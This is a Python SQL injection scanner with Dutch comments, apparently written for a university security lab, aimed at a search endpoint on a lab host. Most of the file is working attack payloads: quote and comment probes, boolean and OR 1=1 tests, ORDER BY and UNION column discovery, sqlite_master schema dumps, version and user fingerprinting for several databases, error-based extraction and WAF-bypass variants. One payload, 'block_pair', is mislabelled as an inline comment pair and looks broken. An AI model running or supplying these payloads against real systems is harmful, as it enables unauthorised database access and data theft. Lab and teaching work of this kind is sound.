#!/usr/bin/env python3
"""
SQLi-test op /search?q=<input>.
Vergelijkt elke payload met een baseline en markeert afwijkingen.

Categorieën:
  - quote-test         -> is het injectable?
  - commentaar         -> welke comment-stijl werkt?
  - boolean-based      -> verschil in respons = blind SQLi
  - ORDER BY / UNION   -> kolom-aantal + welke kolom zichtbaar
  - fingerprint        -> welke DB (SQLite/MySQL/PG/MSSQL)
  - WAF bypass         -> spaties vermommen
"""
import urllib.parse, urllib.request, urllib.error
import json, sys

BASE = "http://cns-test.idlab.uantwerpen.be:50013/search?q="

# De payloads staan in de vorm: test' <injectie>
# - `-- ` (met spatie!) is comment in SQLite/MSSQL
# - `#` is comment in MySQL
# - `/*` onafgesloten werkt in SQLite/MySQL/PG
# - `/**/` is een inline spatie-vervanger (WAF bypass)
PROBES = [
    # --- quote-test: error = injectable ---
    ("baseline",           "test"),
    ("single_quote",       "'"),
    ("double_quote",       '"'),
    ("backslash",          "\\"),
    ("null_byte",          "\x00"),

    # --- commentaar-stijlen ---
    ("dash_sp",            "test'-- "),         # SQLite: -- + spatie
    ("dash_no_sp",         "test'--"),          # vaak GEEN comment
    ("hash",               "test'#"),           # MySQL
    ("block_open",         "test'/*"),          # onafgesloten = rest comment
    ("block_pair",         "test'SELECT/ndata/nFROM/nParts"),        # inline

    # --- boolean-based (vergelijk shape met baseline) ---
    ("bool_true_dash",     "test' AND '1'='1'-- "),
    ("bool_false_dash",    "test' AND '1'='2'-- "),
    ("bool_true_num",      "test' AND 1=1-- "),
    ("bool_false_num",     "test' AND 1=2-- "),
    ("bool_waf_bypass",    "test'/**/AND/**/1=1--"),
    ("bool_open_comment",  "test' AND 1=1/*"),

    # --- OR-truc (meer resultaten dan baseline) ---
    ("or_true",            "test' OR 1=1-- "),
    ("or_false",           "test' OR 1=2-- "),
    ("or_open",            "test' OR 1=1/*"),

    # --- ORDER BY: kolom-aantal ---
    *[ (f"orderby_{n}", f"test' ORDER BY {n}-- ") for n in (1,2,3,4,5,6,10) ],
    ("orderby_99",         "test' ORDER BY 99-- "),

    # --- UNION met oplopend aantal kolommen ---
    *[ (f"union_{n}",      f"test' UNION SELECT {'NULL,'*(n-1)}NULL-- ") for n in (1,2,3,4,5) ],

    # --- fingerprinting ---
    # SQLite (past bij "unrecognized token" / "near X: syntax error")
    ("sqlite_version",     "test' UNION SELECT sqlite_version(),NULL--"),
    ("sqlite_master",      "test' UNION SELECT name,sql FROM sqlite_master--"),
    ("sqlite_tables",      "test' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--"),
    # MySQL
    ("mysql_version",      "test' UNION SELECT version(),NULL-- "),
    ("mysql_db",           "test' UNION SELECT database(),NULL-- "),
    ("mysql_user",         "test' UNION SELECT user(),NULL-- "),
    ("mysql_at_ver",       "test' UNION SELECT @@version,NULL-- "),
    # PostgreSQL
    ("pg_version",         "test' UNION SELECT version(),NULL-- "),
    ("pg_cur_db",          "test' UNION SELECT current_database(),NULL-- "),
    # MSSQL
    ("mssql_at_at_ver",    "test' UNION SELECT @@version,NULL-- "),
    ("mssql_dbname",       "test' UNION SELECT db_name(),NULL-- "),
    ("mssql_sysuser",      "test' UNION SELECT system_user,NULL-- "),

    # --- error-based (werkt als error-body terugkomt) ---
    ("err_cast",           "test' AND 1=CAST('a' AS INT)--"),
    ("err_extractvalue",   "test' AND extractvalue(1,concat(0x7e,version()))--"),
    ("err_updatexml",      "test' AND updatexml(1,concat(0x7e,version()),1)--"),

    # --- WAF bypass-varianten ---
    ("waf_upper",          "test' Or 1=1--"),
    ("waf_mixed",          "test' oR 1=1--"),
    ("waf_comment_split",  "test' OR/**/1=1--"),
    ("waf_newline",        "test'\nOR 1=1--"),
    ("waf_tab",            "test'\tOR\t1=1--"),
    ("waf_urlenc_or",      "test' %4f%52 1=1--"),
    ("waf_concat_pipe",    "test'||(SELECT'a')||'"),
]


def search(payload: str):
    url = BASE + urllib.parse.quote(payload, safe="")
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.status, r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")
    except Exception as e:
        return "ERR", str(e)


def shape(body: str):
    """Korte signatuur: aantal results als JSON, anders ruwe lengte."""
    try:
        j = json.loads(body)
        if isinstance(j, dict) and "results" in j:
            return f"n={len(j['results'])}"
    except Exception:
        pass
    return f"len={len(body)}"


def main():
    base_status, base_body = search("test")
    base_shape = shape(base_body)
    print(f"[baseline] {base_status} {base_shape} {base_body[:80]!r}\n")

    for label, payload in PROBES:
        status, body = search(payload)
        s = shape(body)
        short = " ".join(body.split())[:70]

        tag = ""
        if status == 200 and s != base_shape:
            tag = "  <-- AFWIJKEND (injectable?)"
        elif status == 400:
            tag = "  <-- SQL error"
        elif status == "ERR":
            tag = "  <-- VERBROKEN (WAF/RST)"
        print(f"[{label:20s}] {str(status):4s} {s:10s} | {short}{tag}")


if __name__ == "__main__":
    main()